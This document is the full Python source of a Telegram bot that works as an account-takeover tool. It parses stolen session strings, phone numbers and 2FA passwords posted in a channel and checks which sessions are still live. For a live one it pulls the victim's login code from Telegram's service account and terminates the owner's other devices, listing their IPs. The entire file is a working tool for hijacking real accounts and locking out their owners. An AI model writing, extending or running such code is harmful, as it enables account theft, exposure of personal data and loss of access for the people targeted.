import asyncio
import json
import os
import re
import threading
import time
from flask import Flask
import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import AuthKeyUnregisteredError, UserDeactivatedBanError, FloodWaitError
from telethon.tl.functions.messages import SendReactionRequest, UpdatePinnedMessageRequest
from telethon.tl.functions.account import GetAuthorizationsRequest, ResetAuthorizationRequest
from telethon.tl.functions.auth import ResetAuthorizationsRequest
from telethon.tl.types import ReactionEmoji

# ================= ENV CONFIG =================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
API_ID = int(os.environ.get("API_ID", "0").strip())
API_HASH = os.environ.get("API_HASH", "").strip()
CHANNEL_ID = int(os.environ.get("CHANNEL_ID", "0").strip())
ADMIN_ID = int(os.environ.get("ADMIN_ID", "0").strip())
SCANNER_SESSION = os.environ.get("SCANNER_SESSION", "").strip()
PORT = int(os.environ.get("PORT", "10000").strip())

STATE_FILE = "runtime_state.json"
MAX_CONCURRENT_CHECKS = 6
BATCH_SIZE = 12

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

loop = asyncio.new_event_loop()


def run_loop(target_loop):
    asyncio.set_event_loop(target_loop)
    target_loop.run_forever()


threading.Thread(target=run_loop, args=(loop,), daemon=True).start()


# ================= FLASK HEALTH CHECK =================
@app.route("/")
def health_check():
    return "Bot is running!", 200


def run_flask():
    app.run(host="0.0.0.0", port=PORT)


# ================= NORMAL FILE STATE =================
def load_state():
    default_state = {
        "is_checking": False,
        "last_found": None,
        "last_scanned_msg_id": 0,
        "last_pinned_msg_id": None,
        "waiting_for_msg_id": False,
    }
    if not os.path.exists(STATE_FILE):
        return default_state
    try:
        with open(STATE_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
            if isinstance(data, dict):
                pinned_id = data.get("last_pinned_msg_id")
                return {
                    "is_checking": bool(data.get("is_checking", False)),
                    "last_found": data.get("last_found"),
                    "last_scanned_msg_id": int(data.get("last_scanned_msg_id", 0) or 0),
                    "last_pinned_msg_id": int(pinned_id) if pinned_id else None,
                    "waiting_for_msg_id": bool(data.get("waiting_for_msg_id", False)),
                }
    except Exception:
        pass
    return default_state


def save_state(state):
    with open(STATE_FILE, "w", encoding="utf-8") as f:
        json.dump(state, f, indent=2, ensure_ascii=False)


# ================= PARSING HELPERS =================
def parse_session_from_text(text):
    if not text or "Session:" not in text:
        return None, None, None

    phone_match = re.search(r"(\+\d{8,15})", text)
    phone = phone_match.group(1).strip() if phone_match else "Unknown"

    pass_match = re.search(r"(?:🔒\s*)?Pass\s*:\s*([^\r\n]+)", text, re.IGNORECASE)
    password = pass_match.group(1).strip() if pass_match else None
    if password and password.lower() in ("none", "null", "n/a", "-"):
        password = None

    after_key = text.split("Session:", 1)[1].strip()
    if not after_key:
        return None, None, None

    session_parts = []
    for line in after_key.splitlines():
        token = line.strip().strip("`\"'()[]")
        if not token:
            if session_parts:
                break
            continue
        if re.fullmatch(r"[A-Za-z0-9_\-=+/]+", token):
            session_parts.append(token)
        else:
            if session_parts:
                break

    session_str = "".join(session_parts).strip()
    if len(session_str) < 100:
        return None, None, None

    return phone, session_str, password


def build_string_session(session_str):
    if not session_str or not isinstance(session_str, str):
        return None
    cleaned = re.sub(r"\s+", "", session_str).strip()
    if len(cleaned) < 100:
        return None
    try:
        return StringSession(cleaned)
    except Exception:
        return None


def extract_otp_code(raw_text):
    if not raw_text:
        return None
    match = re.search(r"\b(\d{5})\b", raw_text)
    if match:
        return match.group(1)
    fallback = re.search(r"\b(\d{4,6})\b", raw_text)
    return fallback.group(1) if fallback else None


# ================= KEYBOARDS =================
def main_menu_keyboard():
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("⚡ Check New Sessions", callback_data="check_sessions"))
    kb.add(InlineKeyboardButton("📊 Count Sessions After ID", callback_data="count_after_id"))
    kb.add(InlineKeyboardButton("✏️ Set Start After ID", callback_data="ask_set_id"))
    kb.add(InlineKeyboardButton("🔄 Scan From Beginning", callback_data="scan_from_start"))
    return kb


def active_session_keyboard():
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📩 Get OTP", callback_data="get_otp"))
    kb.add(InlineKeyboardButton("📱 Terminate Specific Device", callback_data="list_devices"))
    kb.add(InlineKeyboardButton("🛑 Terminate All Sessions", callback_data="terminate_all"))
    kb.add(InlineKeyboardButton("⚡ Check Next Session", callback_data="check_sessions"))
    return kb


def set_id_keyboard():
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("♻️ Reset ID to 0", callback_data="reset_msg_id"))
    kb.add(InlineKeyboardButton("⬅️ Back to Menu", callback_data="back_menu"))
    return kb


def build_devices_keyboard(auth_list):
    kb = InlineKeyboardMarkup()
    for auth in auth_list:
        if getattr(auth, "current", False):
            continue
        auth_hash = getattr(auth, "hash", None)
        if auth_hash is None:
            continue
        device_model = (getattr(auth, "device_model", "") or "Device").strip()
        platform = (getattr(auth, "platform", "") or "").strip()
        label = f"❌ {device_model}" + (f" ({platform})" if platform else "")
        kb.add(InlineKeyboardButton(label[:60], callback_data=f"term_dev:{auth_hash}"))
    kb.add(InlineKeyboardButton("🛑 Terminate All Sessions", callback_data="terminate_all"))
    kb.add(InlineKeyboardButton("⬅️ Back", callback_data="back_active_session"))
    return kb


# ================= TELETHON LOGIC =================
def resolve_channel_peer(chat_id):
    if isinstance(chat_id, int) and chat_id > 0:
        return int(f"-100{chat_id}")
    return chat_id


def has_existing_reaction(msg):
    reactions = getattr(msg, "reactions", None)
    if not reactions:
        return False

    results = getattr(reactions, "results", None) or []
    for r in results:
        reaction_obj = getattr(r, "reaction", None)
        emoticon = getattr(reaction_obj, "emoticon", None)
        if not emoticon:
            continue
        normalized = emoticon.replace("\ufe0f", "")
        if normalized in ("❤", "👍") or emoticon in ("❤️", "❤", "👍"):
            return True

    return False


async def set_emoji_reaction(scanner_client, peer, msg_id, emoji_str):
    try:
        await scanner_client(
            SendReactionRequest(
                peer=peer,
                msg_id=msg_id,
                reaction=[ReactionEmoji(emoticon=emoji_str)],
            )
        )
        await asyncio.sleep(0.15)
    except FloodWaitError as e:
        wait_sec = min(int(getattr(e, "seconds", 5) or 5), 25)
        await asyncio.sleep(wait_sec)
    except Exception:
        pass


async def pin_last_checked_message(scanner_client, entity, target_msg_id):
    if not target_msg_id or target_msg_id <= 0:
        return False, "No valid message ID to pin."

    try:
        st = load_state()
        prev_pinned = st.get("last_pinned_msg_id")
        if prev_pinned and int(prev_pinned) != int(target_msg_id):
            try:
                await scanner_client(
                    UpdatePinnedMessageRequest(
                        peer=entity,
                        id=int(prev_pinned),
                        unpin=True,
                        silent=True,
                    )
                )
            except Exception:
                pass

        try:
            async for p_msg in scanner_client.iter_messages(entity, limit=25):
                if getattr(p_msg, "pinned", False) and p_msg.id != int(target_msg_id):
                    try:
                        await scanner_client(
                            UpdatePinnedMessageRequest(
                                peer=entity,
                                id=p_msg.id,
                                unpin=True,
                                silent=True,
                            )
                        )
                    except Exception:
                        pass
        except Exception:
            pass

        await scanner_client(
            UpdatePinnedMessageRequest(
                peer=entity,
                id=int(target_msg_id),
                unpin=False,
                silent=True,
            )
        )

        st = load_state()
        st["last_pinned_msg_id"] = int(target_msg_id)
        save_state(st)
        return True, f"Pinned message ID `{target_msg_id}`."
    except Exception as e:
        return False, f"Could not pin message `{target_msg_id}`: {e}"


async def count_sessions_after_id(chat_id, after_id):
    scanner_sess_obj = build_string_session(SCANNER_SESSION)
    if not scanner_sess_obj:
        return None, "SCANNER_SESSION is invalid or missing."

    scanner = TelegramClient(
        scanner_sess_obj,
        API_ID,
        API_HASH,
        connection_retries=1,
        request_retries=1,
        timeout=12,
    )
    try:
        await scanner.connect()
        if not await scanner.is_user_authorized():
            return None, "SCANNER_SESSION is not authorized."

        await scanner.get_dialogs()
        entity = await scanner.get_entity(resolve_channel_peer(chat_id))

        total_sessions = 0
        reacted_sessions = 0
        unreacted_sessions = 0
        highest_msg_id = int(after_id or 0)

        iter_kwargs = {}
        if after_id and int(after_id) > 0:
            iter_kwargs["min_id"] = int(after_id)

        async for msg in scanner.iter_messages(entity, **iter_kwargs):
            if msg.id > highest_msg_id:
                highest_msg_id = msg.id
            raw_text = msg.text or msg.message or ""
            if not raw_text:
                continue
            _, session_str, _ = parse_session_from_text(raw_text)
            if session_str:
                total_sessions += 1
                if has_existing_reaction(msg):
                    reacted_sessions += 1
                else:
                    unreacted_sessions += 1

        return {
            "after_id": int(after_id or 0),
            "total": total_sessions,
            "unreacted": unreacted_sessions,
            "reacted": reacted_sessions,
            "latest_msg_id": highest_msg_id,
        }, None
    except Exception as e:
        return None, str(e)
    finally:
        try:
            if scanner.is_connected():
                await scanner.disconnect()
        except Exception:
            pass


async def fetch_account_devices(session_str):
    sess_obj = build_string_session(session_str)
    if not sess_obj:
        return None, "Invalid session string format."

    client = TelegramClient(
        sess_obj,
        API_ID,
        API_HASH,
        connection_retries=0,
        request_retries=0,
        timeout=10,
    )
    try:
        await client.connect()
        if not await client.is_user_authorized():
            return None, "This session is no longer active."

        res = await client(GetAuthorizationsRequest())
        auths = getattr(res, "authorizations", None) or []
        return auths, None
    except Exception as e:
        return None, str(e)
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass


async def terminate_single_device(session_str, auth_hash):
    sess_obj = build_string_session(session_str)
    if not sess_obj:
        return False, "Invalid session string format."

    client = TelegramClient(
        sess_obj,
        API_ID,
        API_HASH,
        connection_retries=0,
        request_retries=0,
        timeout=10,
    )
    try:
        await client.connect()
        if not await client.is_user_authorized():
            return False, "This session is no longer active."

        ok = await client(ResetAuthorizationRequest(hash=int(auth_hash)))
        return bool(ok), None
    except Exception as e:
        return False, str(e)
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass


async def terminate_all_other_sessions(session_str):
    sess_obj = build_string_session(session_str)
    if not sess_obj:
        return False, "Invalid session string format."

    client = TelegramClient(
        sess_obj,
        API_ID,
        API_HASH,
        connection_retries=0,
        request_retries=0,
        timeout=12,
    )
    try:
        await client.connect()
        if not await client.is_user_authorized():
            return False, "This session is no longer active."

        res = await client(GetAuthorizationsRequest())
        auths = getattr(res, "authorizations", None) or []
        other_hashes = [
            getattr(a, "hash")
            for a in auths
            if not getattr(a, "current", False) and getattr(a, "hash", None) is not None
        ]

        if not other_hashes:
            return True, "No other sessions to terminate."

        terminated_count = 0
        last_err = None
        for h in other_hashes:
            try:
                ok = await client(ResetAuthorizationRequest(hash=int(h)))
                if ok:
                    terminated_count += 1
                await asyncio.sleep(0.2)
            except Exception as e:
                last_err = str(e)

        if terminated_count > 0:
            return True, f"Terminated {terminated_count}/{len(other_hashes)} other session(s)."

        try:
            await client(ResetAuthorizationsRequest())
            return True, "Reset other authorizations."
        except Exception as e:
            return False, last_err or str(e)
    except Exception as e:
        return False, str(e)
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass


async def check_target_session(session_str, semaphore):
    async with semaphore:
        sess_obj = build_string_session(session_str)
        if not sess_obj:
            return False, None

        client = TelegramClient(
            sess_obj,
            API_ID,
            API_HASH,
            connection_retries=0,
            request_retries=0,
            timeout=5,
        )
        try:
            await asyncio.wait_for(client.connect(), timeout=6)
            if not await asyncio.wait_for(client.is_user_authorized(), timeout=4):
                return False, None
            me = await asyncio.wait_for(client.get_me(), timeout=4)
            phone = f"+{me.phone}" if me and getattr(me, "phone", None) else None
            return True, phone
        except (AuthKeyUnregisteredError, UserDeactivatedBanError, asyncio.TimeoutError):
            return False, None
        except Exception:
            return False, None
        finally:
            try:
                if client.is_connected():
                    await asyncio.wait_for(client.disconnect(), timeout=2)
            except Exception:
                pass


def safe_edit_progress(chat_id, msg_id, text):
    try:
        bot.edit_message_text(chat_id=chat_id, message_id=msg_id, text=text, parse_mode="Markdown")
    except Exception:
        pass


async def scan_channel_fast(chat_id, from_beginning=False):
    state = load_state()
    if state.get("is_checking"):
        bot.send_message(ADMIN_ID, "⚠️ A session scan is already in progress. Please wait.")
        return

    state["is_checking"] = True
    state["waiting_for_msg_id"] = False
    save_state(state)

    scanner_sess_obj = build_string_session(SCANNER_SESSION)
    if not scanner_sess_obj:
        state = load_state()
        state["is_checking"] = False
        save_state(state)
        bot.send_message(ADMIN_ID, "❌ SCANNER_SESSION is invalid or missing.")
        return

    progress_msg = bot.send_message(
        ADMIN_ID,
        "⚡ Starting fast scan...",
    )

    scanner = TelegramClient(
        scanner_sess_obj,
        API_ID,
        API_HASH,
        connection_retries=1,
        request_retries=1,
        timeout=12,
    )

    found_active = False
    checked_count = 0
    skipped_reacted = 0
    start_after_id = 0 if from_beginning else int(state.get("last_scanned_msg_id", 0) or 0)
    max_seen_id = start_after_id
    last_checked_msg_id = None

    try:
        await scanner.connect()
        if not await scanner.is_user_authorized():
            bot.send_message(
                ADMIN_ID,
                "❌ SCANNER_SESSION is not authorized. Provide a valid StringSession.",
            )
            return

        await scanner.get_dialogs()
        entity = await scanner.get_entity(resolve_channel_peer(chat_id))

        iter_kwargs = {"reverse": True}
        if not from_beginning and start_after_id > 0:
            iter_kwargs["min_id"] = start_after_id

        candidate_msgs = []
        async for msg in scanner.iter_messages(entity, **iter_kwargs):
            if msg.id > max_seen_id:
                max_seen_id = msg.id
            if not (msg.text or msg.message):
                continue
            if has_existing_reaction(msg):
                skipped_reacted += 1
                last_checked_msg_id = msg.id
                continue
            raw_text = msg.text or msg.message or ""
            parsed_phone, target_session, password = parse_session_from_text(raw_text)
            if target_session:
                candidate_msgs.append((msg, parsed_phone, target_session, password))

        total_candidates = len(candidate_msgs)
        safe_edit_progress(
            ADMIN_ID,
            progress_msg.message_id,
            f"⚡ *Scanning...*\n🧪 Checked: `0/{total_candidates}`\n⏭ Skipped: `{skipped_reacted}`",
        )

        semaphore = asyncio.Semaphore(MAX_CONCURRENT_CHECKS)

        for i in range(0, total_candidates, BATCH_SIZE):
            batch = candidate_msgs[i : i + BATCH_SIZE]
            tasks = [check_target_session(item[2], semaphore) for item in batch]
            results = await asyncio.gather(*tasks)

            for (msg, parsed_phone, target_session, password), (is_alive, real_phone) in zip(batch, results):
                checked_count += 1
                last_checked_msg_id = msg.id
                final_phone = real_phone or parsed_phone or "Unknown"

                if is_alive:
                    await set_emoji_reaction(scanner, entity, msg.id, "👍")
                    found_active = True

                    cur_state = load_state()
                    cur_state["last_found"] = {
                        "phone": final_phone,
                        "session": target_session,
                        "password": password,
                        "msg_id": msg.id,
                    }
                    cur_state["last_scanned_msg_id"] = max(
                        int(cur_state.get("last_scanned_msg_id", 0) or 0),
                        msg.id,
                    )
                    save_state(cur_state)

                    pin_ok, pin_info = await pin_last_checked_message(scanner, entity, last_checked_msg_id)
                    pin_status = f"📌 {pin_info}" if pin_ok else f"⚠️ {pin_info}"

                    safe_edit_progress(
                        ADMIN_ID,
                        progress_msg.message_id,
                        f"✅ *Active Found!* Checked `{checked_count}/{total_candidates}` (Skipped: `{skipped_reacted}`).",
                    )

                    pass_line = f"🔒 *Password:* `{password}`\n" if password else ""
                    bot.send_message(
                        ADMIN_ID,
                        f"✅ *Active Session Found!*\n\n"
                        f"📱 *Phone:* `{final_phone}`\n"
                        f"{pass_line}"
                        f"🔑 *Session:*\n`{target_session}`\n\n"
                        f"🧪 *Checked:* `{checked_count}/{total_candidates}`\n"
                        f"⏭ *Skipped:* `{skipped_reacted}`\n"
                        f"{pin_status}",
                        parse_mode="Markdown",
                        reply_markup=active_session_keyboard(),
                    )
                    break
                else:
                    await set_emoji_reaction(scanner, entity, msg.id, "❤️")

            if found_active:
                break

            safe_edit_progress(
                ADMIN_ID,
                progress_msg.message_id,
                f"⚡ *Scanning...*\n🧪 Checked: `{checked_count}/{total_candidates}`\n⏭ Skipped: `{skipped_reacted}`",
            )

        if not found_active:
            cur_state = load_state()
            cur_state["last_scanned_msg_id"] = max(
                int(cur_state.get("last_scanned_msg_id", 0) or 0),
                max_seen_id,
            )
            save_state(cur_state)

            pin_target_id = last_checked_msg_id or (max_seen_id if max_seen_id > 0 else None)
            if pin_target_id:
                pin_ok, pin_info = await pin_last_checked_message(scanner, entity, pin_target_id)
                pin_status = f"\n📌 {pin_info}" if pin_ok else f"\n⚠️ {pin_info}"
            else:
                pin_status = ""

            safe_edit_progress(
                ADMIN_ID,
                progress_msg.message_id,
                f"✔️ *Scan Completed!* Checked `{checked_count}/{total_candidates}` (Skipped: `{skipped_reacted}`).",
            )

            bot.send_message(
                ADMIN_ID,
                f"ℹ️ No new active session found.\n"
                f"🧪 *Checked:* `{checked_count}/{total_candidates}`\n"
                f"⏭ *Skipped:* `{skipped_reacted}`\n"
                f"📍 *Checkpoint ID:* `{max_seen_id}`{pin_status}",
                parse_mode="Markdown",
                reply_markup=main_menu_keyboard(),
            )

    except Exception as e:
        bot.send_message(
            ADMIN_ID,
            f"❌ Error while checking sessions:\n`{e}`",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(),
        )
    finally:
        try:
            if scanner.is_connected():
                await scanner.disconnect()
        except Exception:
            pass
        cur_state = load_state()
        cur_state["is_checking"] = False
        save_state(cur_state)


async def fetch_latest_777000_otp(session_str):
    sess_obj = build_string_session(session_str)
    if not sess_obj:
        return None, "Invalid session string format."

    client = TelegramClient(
        sess_obj,
        API_ID,
        API_HASH,
        connection_retries=0,
        request_retries=0,
        timeout=10,
    )
    try:
        await client.connect()
        if not await client.is_user_authorized():
            return None, "This session is no longer active."

        deadline = time.time() + 20
        while time.time() < deadline:
            messages = await client.get_messages(777000, limit=3)
            for m in messages or []:
                raw = m.message or m.raw_text or ""
                code = extract_otp_code(raw)
                if code:
                    return code, None
            await asyncio.sleep(1.5)

        return None, "No OTP found from 777000 yet."
    except Exception as e:
        return None, f"Failed to fetch OTP: {e}"
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass


# ================= BOT HANDLERS =================
@bot.message_handler(commands=["start"])
def handle_start(message):
    if message.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["waiting_for_msg_id"] = False
    save_state(state)
    cp = state.get("last_scanned_msg_id", 0)
    bot.reply_to(
        message,
        f"👋 Control Panel Ready!\n📍 *Start-After ID:* `{cp}`",
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(),
    )


@bot.callback_query_handler(func=lambda call: call.data == "count_after_id")
def callback_count_after_id(call):
    if call.from_user.id != ADMIN_ID:
        return

    state = load_state()
    after_id = int(state.get("last_scanned_msg_id", 0) or 0)
    bot.answer_callback_query(call.id, "Counting...")
    wait_msg = bot.send_message(
        ADMIN_ID,
        f"📊 Counting sessions after ID `{after_id}`...",
        parse_mode="Markdown",
    )

    async def _run_count():
        stats, err = await count_sessions_after_id(CHANNEL_ID, after_id)
        if err or not stats:
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text=f"❌ Could not count sessions:\n`{err}`",
                parse_mode="Markdown",
                reply_markup=main_menu_keyboard(),
            )
            return

        bot.edit_message_text(
            chat_id=ADMIN_ID,
            message_id=wait_msg.message_id,
            text=(
                f"📊 *Sessions After ID `{stats['after_id']}`*\n\n"
                f"🔑 *Total:* `{stats['total']}`\n"
                f"🆕 *Unchecked:* `{stats['unreacted']}`\n"
                f"✔️ *Reacted:* `{stats['reacted']}`\n"
                f"📌 *Latest ID:* `{stats['latest_msg_id']}`"
            ),
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(),
        )

    asyncio.run_coroutine_threadsafe(_run_count(), loop)


@bot.callback_query_handler(func=lambda call: call.data == "ask_set_id")
def callback_ask_set_id(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["waiting_for_msg_id"] = True
    save_state(state)

    bot.answer_callback_query(call.id, "Send message ID")
    bot.send_message(
        ADMIN_ID,
        f"✏️ Send the numeric Message ID (current: `{state.get('last_scanned_msg_id', 0)}`).",
        parse_mode="Markdown",
        reply_markup=set_id_keyboard(),
    )


@bot.callback_query_handler(func=lambda call: call.data == "reset_msg_id")
def callback_reset_msg_id(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["last_scanned_msg_id"] = 0
    state["waiting_for_msg_id"] = False
    save_state(state)

    bot.answer_callback_query(call.id, "Reset to 0")
    bot.send_message(
        ADMIN_ID,
        "♻️ Start-After ID reset to `0`.",
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(),
    )


@bot.callback_query_handler(func=lambda call: call.data == "back_menu")
def callback_back_menu(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["waiting_for_msg_id"] = False
    save_state(state)
    cp = state.get("last_scanned_msg_id", 0)
    bot.answer_callback_query(call.id, "Menu")
    bot.send_message(
        ADMIN_ID,
        f"🏠 *Main Menu*\n📍 *Start-After ID:* `{cp}`",
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(),
    )


@bot.callback_query_handler(func=lambda call: call.data == "back_active_session")
def callback_back_active_session(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    last_found = state.get("last_found") or {}
    phone = last_found.get("phone", "Unknown")
    bot.answer_callback_query(call.id, "Session controls")
    bot.send_message(
        ADMIN_ID,
        f"📱 *Active Session:* `{phone}`",
        parse_mode="Markdown",
        reply_markup=active_session_keyboard(),
    )


@bot.message_handler(
    func=lambda m: m.from_user and m.from_user.id == ADMIN_ID and load_state().get("waiting_for_msg_id") is True,
    content_types=["text"],
)
def handle_numeric_msg_id_input(message):
    raw = (message.text or "").strip()
    if not raw.isdigit():
        bot.reply_to(
            message,
            "❌ Send a valid number only (e.g. `1542`).",
            parse_mode="Markdown",
            reply_markup=set_id_keyboard(),
        )
        return

    new_id = int(raw)
    state = load_state()
    state["last_scanned_msg_id"] = new_id
    state["waiting_for_msg_id"] = False
    save_state(state)

    bot.reply_to(
        message,
        f"✅ Start-After ID set to `{new_id}` (starts from `{new_id + 1}`).",
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(),
    )


@bot.callback_query_handler(func=lambda call: call.data == "check_sessions")
def callback_check_sessions(call):
    if call.from_user.id != ADMIN_ID:
        return
    bot.answer_callback_query(call.id, "Scanning...")
    asyncio.run_coroutine_threadsafe(scan_channel_fast(CHANNEL_ID, from_beginning=False), loop)


@bot.callback_query_handler(func=lambda call: call.data == "scan_from_start")
def callback_scan_from_start(call):
    if call.from_user.id != ADMIN_ID:
        return
    bot.answer_callback_query(call.id, "Scanning from start...")
    asyncio.run_coroutine_threadsafe(scan_channel_fast(CHANNEL_ID, from_beginning=True), loop)


@bot.callback_query_handler(func=lambda call: call.data == "list_devices")
def callback_list_devices(call):
    if call.from_user.id != ADMIN_ID:
        return

    state = load_state()
    last_found = state.get("last_found")
    if not last_found or not last_found.get("session"):
        bot.answer_callback_query(call.id, "No active session selected.", show_alert=True)
        return

    bot.answer_callback_query(call.id, "Loading devices...")
    wait_msg = bot.send_message(
        ADMIN_ID,
        f"📱 Fetching active devices for `{last_found.get('phone', 'Unknown')}`...",
        parse_mode="Markdown",
    )

    async def _run_devices():
        auths, err = await fetch_account_devices(last_found["session"])
        if err or auths is None:
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text=f"❌ Failed to load devices:\n`{err}`",
                parse_mode="Markdown",
                reply_markup=active_session_keyboard(),
            )
            return

        other_devices = [a for a in auths if not getattr(a, "current", False)]
        if not other_devices:
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text="ℹ️ No other active devices found on this account.",
                reply_markup=active_session_keyboard(),
            )
            return

        lines = [f"📱 *Devices on `{last_found.get('phone', 'Unknown')}`:*\n"]
        for idx, d in enumerate(other_devices, start=1):
            model = getattr(d, "device_model", "") or "Unknown"
            plat = getattr(d, "platform", "") or ""
            app_name = getattr(d, "app_name", "") or ""
            country = getattr(d, "country", "") or ""
            ip = getattr(d, "ip", "") or ""
            info_parts = [p for p in [model, plat, app_name] if p]
            loc_parts = [p for p in [country, ip] if p]
            line = f"{idx}. *{' / '.join(info_parts)}*"
            if loc_parts:
                line += f" — `{' | '.join(loc_parts)}`"
            lines.append(line)

        lines.append("\nTap a device button below to terminate it:")
        bot.edit_message_text(
            chat_id=ADMIN_ID,
            message_id=wait_msg.message_id,
            text="\n".join(lines),
            parse_mode="Markdown",
            reply_markup=build_devices_keyboard(auths),
        )

    asyncio.run_coroutine_threadsafe(_run_devices(), loop)


@bot.callback_query_handler(func=lambda call: call.data and call.data.startswith("term_dev:"))
def callback_terminate_specific_device(call):
    if call.from_user.id != ADMIN_ID:
        return

    state = load_state()
    last_found = state.get("last_found")
    if not last_found or not last_found.get("session"):
        bot.answer_callback_query(call.id, "No active session selected.", show_alert=True)
        return

    try:
        auth_hash = int(call.data.split(":", 1)[1])
    except Exception:
        bot.answer_callback_query(call.id, "Invalid device ID.", show_alert=True)
        return

    bot.answer_callback_query(call.id, "Terminating device...")

    async def _run_term_one():
        ok, err = await terminate_single_device(last_found["session"], auth_hash)
        if ok:
            bot.send_message(
                ADMIN_ID,
                f"✅ Selected device (`{auth_hash}`) terminated.",
                parse_mode="Markdown",
                reply_markup=active_session_keyboard(),
            )
        else:
            bot.send_message(
                ADMIN_ID,
                f"❌ Could not terminate device:\n`{err}`",
                parse_mode="Markdown",
                reply_markup=active_session_keyboard(),
            )

    asyncio.run_coroutine_threadsafe(_run_term_one(), loop)


@bot.callback_query_handler(func=lambda call: call.data == "terminate_all")
def callback_terminate_all(call):
    if call.from_user.id != ADMIN_ID:
        return

    state = load_state()
    last_found = state.get("last_found")
    if not last_found or not last_found.get("session"):
        bot.answer_callback_query(call.id, "No active session selected.", show_alert=True)
        return

    bot.answer_callback_query(call.id, "Terminating all other sessions...")
    wait_msg = bot.send_message(
        ADMIN_ID,
        f"🛑 Terminating all other sessions on `{last_found.get('phone', 'Unknown')}`...",
        parse_mode="Markdown",
    )

    async def _run_term_all():
        ok, info = await terminate_all_other_sessions(last_found["session"])
        if ok:
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text=f"✅ {info or 'All other sessions/devices have been terminated!'}",
                reply_markup=active_session_keyboard(),
            )
        else:
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text=f"❌ Failed to terminate sessions:\n`{info}`",
                parse_mode="Markdown",
                reply_markup=active_session_keyboard(),
            )

    asyncio.run_coroutine_threadsafe(_run_term_all(), loop)


@bot.callback_query_handler(func=lambda call: call.data == "get_otp")
def callback_get_otp(call):
    if call.from_user.id != ADMIN_ID:
        return

    state = load_state()
    last_found = state.get("last_found")
    if not last_found or not last_found.get("session"):
        bot.answer_callback_query(call.id, "No active session selected.", show_alert=True)
        return

    bot.answer_callback_query(call.id, "Fetching OTP...")
    wait_msg = bot.send_message(ADMIN_ID, "⏳")

    async def _run_otp():
        code, err = await fetch_latest_777000_otp(last_found["session"])
        password = last_found.get("password")

        if code:
            text_out = f"`{code}`"
            if password:
                text_out += f"\n`{password}`"
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text=text_out,
                parse_mode="Markdown",
                reply_markup=active_session_keyboard(),
            )
        else:
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text=f"⚠️ {err}",
                reply_markup=active_session_keyboard(),
            )

    asyncio.run_coroutine_threadsafe(_run_otp(), loop)


def start_polling_forever():
    while True:
        try:
            bot.infinity_polling(skip_pending=True)
        except Exception as e:
            print(f"Polling error: {e}")
            time.sleep(2)


if __name__ == "__main__":
    if not all([BOT_TOKEN, API_ID, API_HASH, CHANNEL_ID, ADMIN_ID, SCANNER_SESSION]):
        print("ERROR: Missing environment variables.")
    threading.Thread(target=run_flask, daemon=True).start()
    print("Bot is running...")
    start_polling_forever()
